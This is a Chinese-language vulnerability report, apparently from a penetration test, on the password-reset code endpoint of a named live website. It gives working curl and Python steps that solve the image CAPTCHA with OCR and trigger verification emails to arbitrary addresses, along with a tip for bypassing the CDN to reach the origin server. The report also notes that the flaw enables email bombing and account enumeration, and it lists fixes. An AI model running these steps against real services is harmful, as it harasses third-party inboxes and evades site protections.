# truoux /api/v1/vcode/reset-password：图形码 ddddocr 可过 + 限流只按账号 → 任意邮箱验证码邮件轰炸

来源：task#236 / finding_id=3285（confirmed，low；原 vuln_class=business-logic / auth-validate control）
实例：https://www.truoux.org

## 1. 前置条件
- 零账号 / 零 Cookie / 零 Token。
- 需要 `pip install ddddocr`（4 位数字图形码，实测识别稳定）。
- 一个可控收件箱验证链路（本例用 mail.tm 公共域）。
- 必须 `--noproxy '*'` 直连；发码是真实外发，**不要压测**。

## 2. 两步协议
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# ① 取图形码：返回 key + base64 PNG
curl -sk --noproxy '*' -A "$UA" "https://www.truoux.org/api/v1/vcode/image" -o cap.json
python3 - <<'EOF'
import json,base64
d=json.load(open('cap.json')); d=d.get('data',d)
print('key=', d.get('key') or d.get('ImgKey'))
open('cap.png','wb').write(base64.b64decode((d.get('img') or d.get('image')).split(',')[-1]))
EOF
python3 -c "import ddddocr;print(ddddocr.DdddOcr(show_ad=False).classification(open('cap.png','rb').read()))"

# ② 提交（account 为任意邮箱）
curl -sk --noproxy '*' -A "$UA" -X POST "https://www.truoux.org/api/v1/vcode/reset-password" \
  -H 'Content-Type: application/json' \
  -d '{"account":"<任意邮箱>","regionCode":"+65","ImgCode":"<OCR 结果>","ImgKey":"<上一步 key>"}' \
  -w '\n%{http_code} %{size_download}\n'
# 命中：200 / {"errcode":0} —— 邮件真的发出
```

## 3. 判据（三条）
1. `GET /api/v1/vcode/image` → 200，含 `key` + base64 PNG（4 位数字，OCR 可读）；
2. 正确 ImgCode → `{"errcode":0}`（图形码门被 OCR 通过）；
3. **同一账号**立刻重发 → `1003`（限流命中的是账号维度）；**换一个账号**立刻 → 又 `{"errcode":0}`
   ⇒ 限流键 = 账号，不是 IP/设备 ⇒ 换邮箱即可无限发。

邮件实证：收件箱收到 `Subject: Verification code: 598453`（码值脱敏）。

## 4. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| errcode 非 0 且提示图形码 | OCR 错；重新取图（key 一次性），或放大图片再识别 |
| 一直 1003 | 你复用了同一 account；换账号（这正是本条要证明的点） |
| 200 但收不到信 | 目标邮箱域被拉黑/退信；换公共一次性邮箱域 |
| 403 / CloudFront 拦截 | 打源站：`--resolve www.truoux.org:443:<源站IP>` |
| 000 / 空 | 没加 `--noproxy '*'` |

## 5. 影响与边界（如实）
- 成立：未认证者可用任意邮箱触发验证码邮件，且限流只按账号 ⇒ 可对任意第三方邮箱做大规模发信骚扰（邮件轰炸 / 域名信誉受损），也可用于探测邮箱是否注册。
- 边界：未取得账号接管（**未**用收到的验证码完成口令重置，只验证"码能发出并收到"）；未做规模化压测。
- 修复方向：图形码加噪 + 服务端按 IP/设备/全局多维限流 + 发码前不区分账号存在性。